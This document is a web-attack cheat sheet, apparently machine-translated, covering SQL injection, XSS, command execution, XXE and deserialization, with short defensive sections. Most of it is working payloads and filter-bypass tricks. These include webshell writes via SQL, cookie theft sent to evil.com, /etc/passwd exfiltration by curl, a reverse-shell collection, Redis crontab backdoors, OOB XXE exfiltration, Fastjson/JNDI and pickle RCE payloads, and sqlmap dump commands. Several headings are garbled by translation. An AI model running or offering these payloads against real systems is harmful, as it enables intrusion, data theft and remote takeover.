# Web Injection Security

> Summarized from the knowledge base on the three major types of injection vulnerabilities in the WooYun vulnerability database: SQL injection (27,732 cases), XSS (7,532 cases), and command execution (6,826 cases).
> Data source: wooyun_vulnerabilities.json (88,636 vulnerability records, 2010–2016)
This document is intended solely for security research and defensive reference purposes.

---

## I. SQL Injection

### 1.1 The Nature of the Vulnerability

```
Missing input validation → dynamic SQL string concatenation → breach of semantic boundaries → execution of database commands
```

**Core Formula**: SQL injection = blurring the boundary between code and data + elevating user input to executable SQL commands

### 1.2 Detection Methods

#### Identification of High-Risk Injection Points

| Vector Type | Proportion | Typical Scenario |
|---------|------|---------|
| Login box | 66% | Username/password concatenated directly |
| Search box | 64% | LIKE statement fuzzy matching |
| POST parameters | 60% | Form submission |
| HTTP headers | 26% | UA/Referer/XFF |
| GET parameters | 24% | URL parameters |
| Cookie | 12% | Session identifier processing |

**High-frequency parameter names**: `id`, `sort_id`, `username`, `password`, `type`, `action`, `page`, `name`; ASP.NET-specific: `__viewstate`, `__eventvalidation`

#### Rapid Testing Procedure

```
1. Single-quote/Double-Quote Test → Observe the error message.
Mathematical operations: id=2-1 / id=1*1 → Observational equivalence
3. Boolean test: `and 1=1 / and 1=2` → Compare the difference in responses.
4. Time delay: and sleep (5) → observe response time
5. Sorting exploration: `ORDER BY N` → ascending order leads to an error.
```

#### Database Fingerprint Recognition

| Database | Delay function | System table | Error characteristics |
|-------|---------|-------|---------|
| MySQL | `sleep(N)` / `benchmark` | `information_schema.tables` | "You have an error in your SQL syntax" |
| MSSQL | `WAITFOR DELAY '0:0:N'` | `sysobjects` | "Unclosed quotation mark" |
| Oracle | `dbms_pipe.receive_message('a',N)` | `all_tables` | "ORA-00942" |
| Access | Cartesian product delay | `MSysObjects` | "Microsoft JET Database Engine" |

### 1.3 Injection Techniques and Payloads

#### Boolean blind bet

```sql
id=1 AND 1=1    -- True
id=1 AND 1=2    -- False
id=1' AND '1'='1
id=1 AND ASCII(SUBSTRING((SELECT database()),1,1))>100
-- MySQL RLIKE
id=8 RLIKE (SELECT (CASE WHEN (7706=7706) THEN 8 ELSE 0x28 END))
```

#### Time-blind bidding

```sql
-- MySQL (Practical Techniques for Nested Queries with Delay)
id=(select(2)from(select(sleep(8)))v)
id=(SELECT (CASE WHEN (1=1) THEN SLEEP(5) ELSE 1 END))
-- MSSQL
id=1; WAITFOR DELAY '0:0:5'--
-- Oracle
id=1 AND dbms_pipe.receive_message('a',5)=1
```

#### Joint Query

```sql
id=1 ORDER BY N--              -- Exploration list number
id=-1 UNION SELECT 1,2,3,4,5--  -- Determine the echo position.
id=-1 UNION SELECT 1,database(),version(),user(),5--
id=-1 UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()--
```

#### Error Injection

```sql
-- MySQL extractvalue/updatexml
id=1 AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))
id=1 AND updatexml(1,concat(0x7e,(SELECT @@version),0x7e),1)
-- MySQL floor
id=1 AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
-- MSSQL CONVERT
id=1 AND 1=CONVERT(INT,(SELECT @@version))
-- The CHAR function bypasses character filtering.
' AND 4329=CONVERT(INT,(SELECT CHAR(113)+CHAR(113)+(SELECT CHAR(49))+CHAR(113))) AND 'a'='a
```

### 1.4 WAF/Filter Bypass Techniques

#### Inline comments (the most commonly used)

```sql
/*!50000union*//*!50000select*/1,2,3
/*!UNION*//*!SELECT*/1,2,3
-- DeDeCMS bypassing instances
/*!50000Union*/+/*!50000SeLect*/+1,2,3,concat(0x7C,userid,0x3a,pwd,0x7C),5,6,7,8,9+from+`#@__admin`#
```

#### Encoding Bypassing

```sql
-- Hexadecimal: 'admin' → 0x61646d696e
SELECT * FROM users WHERE name=0x61646d696e
-- URL double encoding:%252f-> /,%2527->'
-- Unicode: %u0027 -> '
```

#### Case Sensitivity + Replacement of Whitespace Characters

```sql
UnIoN SeLeCt--Case Confusion
UNION/**/SELECT/**/1,2,3--Comments replace spaces
UNION%09SELECT--Tab replacement
UNION%0ASELECT--line-break replacement
```

#### Function Substitution

```sql
SUBSTRING -> MID / SUBSTR / LEFT / RIGHT
CONCAT -> CONCAT_WS / ||
CHAR(65) -> characterA
```

#### Logical Equivalence Substitution

```sql
AND 1=1 -> && 1=1 -> & 1
OR 1=1  -> || 1=1 -> | 1
id=1 -> id LIKE 1 / id BETWEEN 1 AND 1 / id IN(1) / id REGEXP '^1$'
-- Bypassing quotation marks
'admin' -> CHAR(97,100,109,105,110) -> 0x61646d696e
```

#### Wide-byte injection (GBK encoding)

```
%bf%27 Bypassing addslashes(): Multibyte characters in GBK encoding consume the backslash character.
```

#### HTTP-layer bypass

```
Parameter pollution: id=1&id=2             -- Repetitive parameter confusion
Chunked transfer: Transfer-Encoding: chunked
X-Forwarded-For injection / Cookie injection — non-conventional injection points
```

### 1.5 Utilization Chain

#### Complete MySQL Exploitation Chain

```sql
-- 1. Information → 2. Database → 3. Table → 4. Column → 5. Data → 6. File → 7. Shell
union select 1,database(),version(),user(),5--
union select 1,group_concat(schema_name),3 from information_schema.schemata--
union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()--
union select 1,group_concat(column_name),3 from information_schema.columns where table_name='users'--
union select 1,group_concat(username,0x3a,password),3 from users--
union select 1,load_file('/etc/passwd'),3--
union select 1,'<?php @system($_POST[cmd]);?>',3 into outfile '/var/www/html/shell.php'--
```

#### Complete MSSQL Exploitation Chain

```sql
union select 1,@@version,db_name(),system_user,5--
union select 1,name,3 from master..sysdatabases--
union select 1,name,3 from sysobjects where xtype='U'--
union select 1,username+':'+password,3 from users--
-- Command execution (requires SA privileges)
EXEC sp_configure 'show advanced options',1;RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1;RECONFIGURE;
exec master..xp_cmdshell 'whoami'--
```

#### Oracle's Use of the Chain

```sql
union select banner,null from v$version where rownum=1--
union select table_name,null from all_tables where rownum<=10--
union select username||':'||password,null from users--
```

#### Access Blind SQL Injection Exploitation Chain

```sql
-- The `information_schema` is missing; the source code needs to be obtained or the table name needs to be guessed.
id=8 AND (SELECT TOP 1 LEN(username) FROM C_User) > 5
id=8 AND ASCII((SELECT TOP 1 MID(username,1,1) FROM C_User)) = 97
-- Use NOT IN for multi-user enumeration.
id=8 AND ASCII((SELECT TOP 1 MID(username,1,1) FROM C_User WHERE id NOT IN (SELECT TOP 1 id FROM C_User))) > 97
```

### 1.6 Defensive Measures

```python
# Parametric queries (preferred)
cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))  # Python
```

```php
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");        // PHP PDO
```

```java
PreparedStatement ps = conn.prepareStatement("SELECT * FROM users WHERE id = ?"); // Java
```

- Parameterized queries/precompiled statements (preferred); stored procedures (secondary option)
- Whitelist input validation + mandatory type conversion for numeric parameters
- Minimum database permissions + error message hiding + WAF deployment

---

## II. XSS: Cross-Site Scripting

### 2.1 The Nature of the Vulnerability

```
User input(data) -> Uncoded output → Browser parses it as code → Script execution
```

**Core formula**: XSS = breach of the trust boundary + output-context obfuscation (semantic changes in data within HTML/JS/CSS/URLs)

### 2.2 Detection Methods

#### High-risk output points

| Output point | Trigger condition | Typical scenario |
|-------|---------|---------|
| User nickname/signature | Page loading | Personal profile page, comments, friends list |
| Search box autocomplete | Search operation | Search results page |
| Comments/Messages | Content Display | Forums, Blogs, Product Reviews |
| File Name/Description | File List | Cloud Drive, Photo Album |
| Email body/title | Open email | Email system |
| Order Notes | View in the backend | E-commerce backend, work order system |

**Hidden output points**(prone to being overlooked): HTTP headers (XFF/UA entries in logs), WAP submissions displayed on PCs, client nicknames rendered in the web interface, draft boxes/review lists.

#### Quick Context Assessment

```
Output at<script> Inside? -> JS context (check the quote type)
Is the output within the attribute value?-> Attribute context (check the attribute type)
Is the output within the tag content?-> HTMLContext (check for special tags)textarea/title)
Output atURLIn China?-> URLContext (check protocol restrictions)
Output atCSSIn China?-> CSSContext (check)expressionsupport)
```

### 2.3 Context Payload

#### HTML Tag Content

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe src="javascript:alert(1)">
```

####HTML attribute value

```html
" onclick=alert(1) "
" onfocus=alert(1) autofocus="
"><script>alert(1)</script><"
" onmouseover=alert(1) x="
```

#### JavaScript Strings

```javascript
';alert(1);//
'-alert(1)-'
\';alert(1);//
</script><script>alert(1)</script>
```

#### URL Context

```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```

### 2.4 WAF/Filter Bypass Techniques

#### Encoding Bypassing

```html
<!-- HTMLentity-->
&#60;script&#62;alert(1)&#60;/script&#62;
&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;
<!-- Base64 + dataprotocol-->
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
<!-- CSScode(IE) -->
xss:\65\78\70\72\65\73\73\69\6f\6e(alert(1))
```

#### Tag/Attribute Transformation

```html
<ScRiPt>alert(1)</sCrIpT>              <!-- Case sensitivity confusion-->
<script/src=//xss.com/x.js>            <!-- Replace spaces with slashes-->
<img src=x onerror=alert(1)>           <!-- No quotation marks-->
<scrscriptipt>alert(1)</scrscriptipt>  <!-- Double-writing to bypass-->
<scr\x00ipt>alert(1)</script>          <!-- Bypassing with null characters-->
```

#### Alternative Event Processor

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<input onfocus=alert(1) autofocus>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<body onload=alert(1)>
```

#### Specific WAF Bypasses

```html
.<script src=http://localhost/1.js>.    <!-- Security Treasure: Add dots before and after-->
<!--[if true]><img onerror=alert(1) src=--> <!-- Annotation interference-->
```

#### Bypassing length restrictions

```html
<script src=//xss.pw/j>                <!-- Shortest external loading-->
<!-- DOMmontage-->
<script>var s=document.createElement('script');s.src='//x.com/x.js';document.body.appendChild(s)</script>
<!-- Bypassing keyword detection via string concatenation-->
<script>window['al'+'ert'](1)</script>
<!-- fromCharCode -->
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>
```

#### Bypassing HTTPOnly Restrictions

- Use the Flash interface to retrieve user information in place of cookies.
- Switch to CSRF mode: directly perform sensitive operations (change password, add an administrator, read the token).

### 2.5 Utilization Chain

#### Cookie Stealing

```html
<script>new Image().src="https://evil.com/c?="+document.cookie</script>
<img src=x onerror="new Image().src='https://evil.com/c?='+document.cookie">
<script>fetch('https://evil.com/c?='+document.cookie)</script>
```

#### Key DOM XSS Sources and Sinks

**Hazard sources**: `location.hash`, `location.search`, `document.referrer`, `window.name`, `document.URL`

**HazardExchange**: `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout`, `element.src/href`

#### Core Logic of the XSS Worm

```javascript
// 1. Obtain the current user identity (cookie/token)
// 2. Construct content that includes its own payload.
// 3. Automatic publication/sharing (AJAX POST)
// 4. Trigger condition: Viewing/accessing leads to dissemination.
function worm(){
    jQuery.post("/api/post", {"content": "<Self-propagating payload>"})
}
worm()
```

#### Combined Utilization Model

```
XSS + CSRF -> Obtain a token to perform management operations
XSS + SQLi -> Blind extraction of cookies-> backend injection
XSS -> Account hijacking → privilege escalation → worm propagation
XSStouch system(Leave a message/work order/feedback) -> Obtain the backend administrator's cookie
```

### 2.6 Defensive Measures

-**Output Encoding**(Core): In the HTML context, HTML entities are used; in the JS context, JS encoding is used; in the URL context, URL encoding is used.
- CSP policy restricts script sources
- HTTP-only protected cookies
- Whitelist input validation (to avoid relying on blacklists, as those are always prone to omissions)
-**Common mistakes**: filtering only `<script>` tags; filtering only lowercase characters; front-end filtering can be bypassed using packet capture and interception; single-instance filtering can be bypassed using double-writing attacks.

---

## III. Command Execution

### 3.1 The Nature of the Vulnerability

```
User input(data) -> Unsanitized concatenation-> enters the system command/code execution context-> OS instruction execution
```

**Core Formula**: Command execution = Data flow pollution + Execution context (Shell/code/expression)

### 3.2 Detection Methods

#### High-Frequency Entry Points

| Entry Type | Proportion | Typical Scenario |
|---------|------|---------|
| File Operations | 68% | Upload, read, and decompress |
| System command function | 62% | exec/system/shell_exec |
| Struts2 Framework | 50% | OGNL Expression Injection |
| SSRF | 30% | URL parameter transmission |
| ping command | 26% | Network diagnostic functions |
| Image Processing | 24% | ImageMagick |
| Java deserialization | 20% | WebLogic/JBoss |

#### Command concatenation operator

| Symbol | Meaning | Execution logic |
|------|------|---------|
| `;` | Separator | Execute sequentially, regardless of the result of the previous command |
| `\|` | Pipeline | Previous output as subsequent input |
| `` ` `` / `$` | Command substitution | Executes an internal command and returns the result |
| `\|\|` | Logical OR | The latter condition is executed only if the former fails |
| `&&` | Logical AND | The subsequent action is executed only if the preceding action succeeds |
| `%0a` / `%0d%0a` | Line break | URL-encoded line-separator |

#### Non-echo Detection

```bash
# DNSLogbesides
ping `whoami`.xxxxx.ceye.io
curl http://`whoami`.xxxxx.ceye.io

# HTTPbesides
curl https://evil.com/?d=`cat /etc/passwd | base64 | tr '\n' '-'`
curl -X POST -d "data=$(cat /etc/passwd)" https://evil.com/c

# time delay
sleep 5
ping -c 5 127.0.0.1

# Writing a file to a web directory
echo "test" > /var/www/html/proof.txt
```

### 3.3 Bypass Techniques

#### Bypassing whitespace

```bash
cat${IFS}/etc/passwd          # ${IFS} Internal field separator
cat$IFS$9/etc/passwd          # The position parameter is empty ($9).
cat%09/etc/passwd             # Tabtab
cat</etc/passwd               # redirect operator
{cat,/etc/passwd}             # Brace expansion
```

#### Keyword Bypassing

```bash
# Separated by quotation marks/backslashes
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd

# Variable concatenation
a=c;b=at;$a$b /etc/passwd

# asterisk wildcard
/bin/ca* /etc/passwd
/bin/c?t /etc/passwd
/???/??t /etc/passwd
```

#### Replacing the `cat` command

```bash
tac  head  tail  more  less  nl  sort  uniq  od -c  xxd  base64  rev  paste
```

#### Encoding Bypassing

```bash
# Base64
echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d | bash
bash -c "$(echo Y2F0IC9ldGMvcGFzc3dk | base64 -d)"

# Hex
echo -e "\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64" | bash
$(printf "\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64")
```

### 3.4 Exploit Chains and Payloads

#### Framework/Component Vulnerability Payloads

**ImageMagick (CVE-2016-3714)**:

```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/"|bash -i >& /dev/tcp/ATTACKER/8080 0>&1 &")'
pop graphic-context
```

**Struts2 S2-045**:

```
Content-Type: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test',123*123)}.multipart/form-data
```

**Struts2 OGNL Arbitrary Command Execution**:

```
${(#_memberAccess["allowStaticMethodAccess"]=true,#a=@java.lang.Runtime@getRuntime().exec('whoami').getInputStream(),#b=new java.io.InputStreamReader(#a),#c=new java.io.BufferedReader(#b),#d=new char[50000],#c.read(#d),#out=@org.apache.struts2.ServletActionContext@getResponse().getWriter(),#out.println(#d),#out.close())}
```

**Bypassing the Elasticsearch Groovy sandbox**:

```json
{"size":1,"script_fields":{"x":{"script":"java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"}}}
```

**Redis unauthenticated write access to SSH public keys/Crontab**:

```bash
redis-cli -h target
config set dir /root/.ssh && config set dbfilename authorized_keys
set x "\n\nssh-rsa AAAA...\n\n" && save
# or write crontab
config set dir /var/spool/cron && config set dbfilename root
set x "\n\n*/1 * * * * /bin/bash -i >& /dev/tcp/attacker/8080 0>&1\n\n" && save
```

#### Reverse Shell Collection

```bash
# Bash
bash -i >& /dev/tcp/ATTACKER/PORT 0>&1

# Python
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"]);'

# Perl
perl -e 'use Socket;$i="ATTACKER";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# PHP
php -r '$sock=fsockopen("ATTACKER",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'

# NC without-e parameter
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER PORT >/tmp/f

# PowerShell (Windows)
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER",PORT);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII).GetBytes($r),0,$r.Length)}
```

#### PHP Dangerous Function Hierarchy

| Level | Function | Capability |
|-----|------|-----|
| L1 Code Level | `eval`, `assert(PHP5)`, `create_function`, `preg_replace(/e)` | PHP code execution |
| L2 Shell level | `system`, `passthru`, `shell_exec`, backticks | System commands are echoed |
| L3 Process Level | `exec`, `popen`, `proc_open`, `pcntl_exec` | Subprocess execution |
| L4 callback level | `call_user_func`, `array_map` | Indirect function call |

#### PHP WAF Bypass Techniques

```php
// String concatenation
$func = 'sys'.'tem'; $func('whoami');
// variable function
$a='sys';$b='tem';($a.$b)('whoami');
// Code obfuscation
base64_decode('c3lzdGVt')           // system
str_rot13('flfgrz')                 // system
chr(115).chr(121).chr(115).chr(116).chr(101).chr(109) // system
// String operations
strrev('metsys')('whoami');
implode('',array('s','y','s','t','e','m'))('whoami');
```

#### Bypassing `disable_functions`

| Method | Principle | Conditions |
|-----|------|-----|
| LD_PRELOAD | Hijacks system library functions; calling `mail` triggers the loading of the malicious `.so` file | The `.so` file can be uploaded; `so + mail` is usable |
| Shellshock | Bash <= 4.3 environment variable injection | Old versions of Bash |
| Apache Mod_CGI |.htaccess configuration for CGI execution | Apache + AllowOverride |
| PHP-FPM/FastCGI | Modify PHP configuration to execute code | Accessible FPM port/SSRF |
| ImageMagick | Delegate function command execution | Using IM to process images |
| Windows COM | WScript.Shell component | Windows + COM extensions |

The core functionality of LD_PRELOAD utilizes**:

```php
// Uploads a malicious.so file (which hijacks the geteuid function and internally calls system()).
putenv("LD_PRELOAD=/tmp/exploit.so");
mail("a@a.com","test","test");  // mail() starts the sendmail process-> loads the.so file-> executes the command.
```

### 3.5 Defensive Measures

```php
// Best practices: whitelist validation + escapeshellarg
if (filter_var($_GET['ip'], FILTER_VALIDATE_IP)) {
    system("ping " . escapeshellarg($_GET['ip']));
}
```

- Avoid directly invoking system commands; use built-in language functions instead.
- Parametric execution (array parameter passing): string concatenation is prohibited.
- `escapeshellarg` + `escapeshellcmd` escape sequence
- Whitelist validation input + type checking
- `disable_functions` Disable dangerous functions (note: be aware of the risk of bypassing these restrictions)
- Run the web service with the principle of least privilege + container/chroot isolation
- Update framework components promptly (Struts2/WebLogic/ImageMagick, etc.)

---

## IV. XXE (XML External Entity Injection)

### 4.1 Nature of the Vulnerability

```
XMLimport-> Parser enables DTD/external entities → Entity references are resolved and executed → File reading/SSRF/RCE
```

**Core formula**: XXE = XML parser allowing external entity references + user-controllable XML input

### 4.2 Detection Methods

**Identification of high-risk entry points**

| Entry Type | Detection Features | Typical Scenario |
|----------|----------|----------|
| API interface | Content-Type contains `text/xml` or `application/xml` | RESTful API, SOAP web services |
| File uploads | SVG images, DOCX/XLSX/PPTX files (essentially ZIP files containing XML) | Profile picture uploads, document imports |
| Data Analysis | XML configuration import, RSS/Atom subscriptions | Backend management, aggregation features |
| Protocol Interactions | SAML authentication, WebDAV, XMPP | SSO login, file management |

**Rapid Detection Process**

```
1. Identify the XML processing interface → Modify the Content-Type to application/xml and test.
2. Send the basic DTD declaration → Observe whether parsing occurs (and note any error differences).
3. Attempt external entity reference → read a known file using the file protocol
4. In the absence of an echo response → OOB out-of-band communication (DNS/HTTP reconnection)
```

### 4.3 Classic Payload

#### File Reading (with echo)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

#### SSRF Internal Network Discovery

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://internal:8080/">]>
<foo>&xxe;</foo>

<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<foo>&xxe;</foo>
```

#### Blind Injection – OOB External Data

```xml
<!-- External DTD (the attacker's server hosts evil.dtd) -->
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd"> %xxe;]>

<!-- evil.dtdcontent: -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?d=%file;'>">
%eval;
%exfil;
```

#### Error Message Display

```xml
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % error "<!ENTITY &#x25; e SYSTEM 'file:///nonexistent/%file;'>">
  %error;
  %e;
]>
```

### 4.4 Bypass Techniques

| Bypass Method | Approach | Applicable Scenarios |
|----------|------|----------|
| Encoding bypass | UTF-16BE/LE and UTF-7 encoded XML | WAF based on ASCII pattern matching |
| Parameter entity nesting | `%entity;` replaces `&entity;` | Filter the generic entity `&` |
| XInclude | `<xi:include href="file:///etc/passwd"/>` | The DOCTYPE declaration cannot be controlled |
| SVG embedding | XXE entities embedded in SVG files | Image uploads only |
| Embed DOCX/XLSX files | Modify `[Content_Types].xml` within Office documents | Document upload functionality |
| CDATA wrapping | Use CDATA sections to bypass special-character restrictions | Reading files containing XML special characters |

### 4.5 Defensive Measures

```java
// Java: Disable DTDs and external entities
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
```

- Disable DTD processing and external entity resolution (preferred)
- Use JSON instead of XML for data exchange.
- Implement whitelist validation and upgrade the XML parsing library.
- WAF rule blocks the keywords `<!DOCTYPE`/`<!ENTITY`/`SYSTEM`

---

## V. Deserialization Vulnerabilities

### 5.1 The Nature of the Vulnerability

```
Serialized data(unlikelihood) -> Deserialization function-> Object reconstruction triggers magic methods/callbacks-> Execution of malicious logic
```

**Core formula**: Deserialization RCE = controllable serialized input + dangerous class present in the classpath/scope + reachable exploitation chain (Gadget Chain)

### 5.2 Java Deserialization

**Inspection Mark**

```
Binary stream: AC ED 00 05 (hexHead)
Base64:   rO0AB (Encoded header)
Common locations: cookies, ViewState, JMX, RMI, the T3 protocol, and the HTTP body
```

**Use the Chain Speed Checker**

| Usage Chain | Dependency Library | Trigger Method | Tool |
|--------|--------|----------|------|
| Commons-Collections | commons-collections 3.x/4.x | InvokerTransformer | ysoserial |
| Spring | spring-core + spring-beans | MethodInvokeTypeProvider | ysoserial |
| Fastjson | fastjson <1.2.68 | `@type` autoType | Manual/custom tool |
| Jackson | jackson-databind | Polymorphic deserialization | ysoserial |
| JNDI injection | JDK <8u191 | LDAP/RMI remote class loading | JNDIExploit/marshalsec |

**Classic Fastjson Payload**

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com:1389/Exploit","autoCommit":true}

// 1.2.47 Cache Bypassing
{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker/","autoCommit":true}}
```

**toolchain**

```bash
# ysoserial payload generation
java -jar ysoserial.jar CommonsCollections1 "whoami" | base64

# JNDI Injection Service
java -jar JNDIExploit.jar -i attacker_ip

# Marshalsec launches malicious LDAP/RMI attacks.
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://attacker/#Exploit"
```

### 5.3 PHP Deserialization

**Inspection Mark**

```
form: O:4:"User":2:{s:4:"name";s:5:"admin";s:3:"age";i:25;}
Key functions: unserialize(), phar://Protocol trigger
```

The**magic method utilizes the chain**

| Method | Triggering Moment | Mode of Utilization |
|------|----------|----------|
| `__wakeup` | When ` unserialize` is called | Attribute overriding → hazardous operation |
| `__destruct` | When the object is destroyed | File deletion/file writing/command execution |
| `__toString` | The object is used as a string | It is concatenated into a dangerous function |
| `__call` | Calling a non-existent method | Chain-call bridge |

**Approach to Constructing POP Chains**

```
1. Finding the entry point: methods that call the `$this->xxx` property within `__wakeup()` or `__destruct()`
2. Bridge pattern: Linking to other classes via __toString(), __call(), and __get().
3. Target: Exploiting dangerous functions such as `system()`, `eval()`, and `file_put_contents()`.
4. Structure: Control attribute values to ensure that the link remains fully connected.
```

**Phar deserialization (no unserialize call required)**

```php
// The file operation function triggers Phar: // deserialization
file_exists('phar://upload/evil.phar');
is_dir('phar://upload/evil.jpg');      // Disguised as an image file extension
```

### 5.4 Python Deserialization

**hazard function**

```python
import pickle, yaml, marshal

# pickle – the most common
pickle.loads(data)      # Deserialization
pickle.load(file)       # Deserializing the file

# YAML – requires a Loader
yaml.load(data)         # Default: insecure (older versions)
yaml.load(data, Loader=yaml.FullLoader)  # Load limiting

# marshal-bytecode level
marshal.loads(data)     # Loading code objects
```

**pickle RCE Payload**

```python
import pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('whoami',))

payload = pickle.dumps(Exploit())
# Equivalent manual construction:
# pickle.loads(b"cos\nsystem\n(S'whoami'\ntR.")
```

**yaml RCE Payload**

```yaml
!!python/object/apply:os.system ['whoami']
# perhaps
!!python/object/new:subprocess.check_output [['whoami']]
```

### 5.5 Defensive Measures

```java
// Java: Whitelist filtering for ObjectInputStream
ObjectInputStream ois = new ObjectInputStream(input) {
    @Override protected Class<?> resolveClass(ObjectStreamClass desc) throws IOException, ClassNotFoundException {
        if (!allowedClasses.contains(desc.getName())) throw new InvalidClassException("Blocked: " + desc.getName());
        return super.resolveClass(desc);
    }
};
```

-**Java**: Upgrade the components (Fastjson/Jackson/Commons-Collections), disable autoType, and use a whitelist-based deserialization filter.
-**PHP**: Avoid using `unserialize` to process user input; use `json_decode` as an alternative; disable the Phar:// protocol.
-**Python**: Use `yaml.safe_load` instead of `yaml.load`; prohibit using pickle to process untrusted data; use JSON.
-**General**: Avoid transmitting data in native serialization formats; uniformly use JSON; implement signing/HMAC verification at the deserialization entry point.

---

## Appendix: Quick Reference Guide to SQLMap

```bash
# Basic inspection
sqlmap -u "http://t/p.php?id=1" --batch
# POSTask
sqlmap -u "http://t/login.php" --data="user=t&pass=t" --batch
# Cookie/HTTP header injection
sqlmap -u "http://t/p.php" --cookie="id=1" --level=2 --batch
sqlmap -u "http://t/p.php" --headers="X-Forwarded-For: 1" --level=3 --batch
# bypassWAF
sqlmap -u "http://t/p.php?id=1" --tamper=space2comment,between --batch
# Data extraction chain
sqlmap ... --dbs
sqlmap ... -D db --tables
sqlmap ... -D db -T tbl --columns
sqlmap ... -D db -T tbl -C c1,c2 --dump
```

